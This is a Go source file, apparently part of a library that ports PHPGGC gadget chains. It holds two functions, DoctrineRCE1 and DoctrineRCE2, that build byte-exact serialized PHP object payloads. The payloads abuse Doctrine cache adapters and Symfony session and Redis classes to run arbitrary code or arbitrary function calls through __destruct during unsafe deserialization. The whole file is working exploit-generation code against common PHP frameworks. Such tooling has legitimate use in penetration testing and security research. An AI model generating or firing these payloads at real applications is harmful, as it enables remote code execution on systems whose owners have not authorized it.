package php

// This file ports the gadget chains in phpggc/gadgetchains/Doctrine/.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. See README.md for the catalog.

// DoctrineRCE1 builds the Doctrine 1.5.1-2.7.2 PHPCode chain by cfreal:
// top-level array with CacheAdapter entries at keys 1000 and 2000 that
// fire on Symfony MockFileSessionStorage hash collision through
// MetadataBag. Wraps the code in <?php ... ?>. Vector: __destruct.
func DoctrineRCE1(code string) []byte {
	wrapped := "<?php " + code + " ?>"

	mockSession := Object(
		"Symfony\\Component\\HttpFoundation\\Session\\Storage\\MockFileSessionStorage",
		Pub("started", Bool(true)),
		Pub("savePath", Str("/tmp")),
		Pub("id", Str("aaa")),
		Pub("data", ArrayOf(Entry(Int(0), Str(wrapped)))),
		Pub("metadataBag", Object(
			"Symfony\\Component\\HttpFoundation\\Session\\Storage\\MetadataBag",
			Pub("storageKey", Str("a")),
		)),
	)
	firstAdapter := Object(
		"Doctrine\\Common\\Cache\\Psr6\\CacheAdapter",
		Pub("deferredItems", ArrayOf(
			Entry(Int(0), Object(
				"Doctrine\\Common\\Cache\\Psr6\\TypedCacheItem",
				Pub("expiry", Int(99999999999999999)),
				Pub("value", Str("test")),
			)),
		)),
		Pub("loader", Int(1)),
		Pub("cache", mockSession),
	)
	secondAdapter := Object(
		"Doctrine\\Common\\Cache\\Psr6\\CacheAdapter",
		Pub("deferredItems", ArrayOf(
			Entry(Int(0), Object(
				"Doctrine\\Common\\Cache\\Psr6\\TypedCacheItem",
				Pub("expiry", Int(0)),
				Pub("value", Str("test")),
			)),
		)),
		Pub("loader", Int(1)),
		Pub("cache", Object(
			"Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter",
			Pub("file", Str("/tmp/aaa.mocksess")),
		)),
	)

	return Dump(ArrayOf(
		Entry(Int(1000), firstAdapter),
		Entry(Int(1000), Int(1)),
		Entry(Int(2000), secondAdapter),
		Entry(Int(2000), Int(1)),
	))
}

// DoctrineRCE2 builds the Doctrine 1.11.0-2.3.2 chain by Synacktiv:
// CacheAdapter::__destruct flushes deferred items through a RedisProxy
// initializer that resolves to function(parameter) via the Symfony
// SchemaAssetsFilterManager. Vector: __destruct.
func DoctrineRCE2(function, parameter string) []byte {
	redis := Object(
		"Symfony\\Component\\Cache\\Traits\\RedisProxy",
		Pub("redis", Str(parameter)),
		Pub("initializer", Object(
			"Doctrine\\Bundle\\DoctrineBundle\\Dbal\\SchemaAssetsFilterManager",
			Pub("schemaAssetFilters", ArrayOf(Entry(Int(0), Str(function)))),
		)),
	)

	return Dump(Object(
		"Doctrine\\Common\\Cache\\Psr6\\CacheAdapter",
		Pub("deferredItems", ArrayOf(Entry(Int(0), redis))),
		Pub("loader", Int(1)),
	))
}
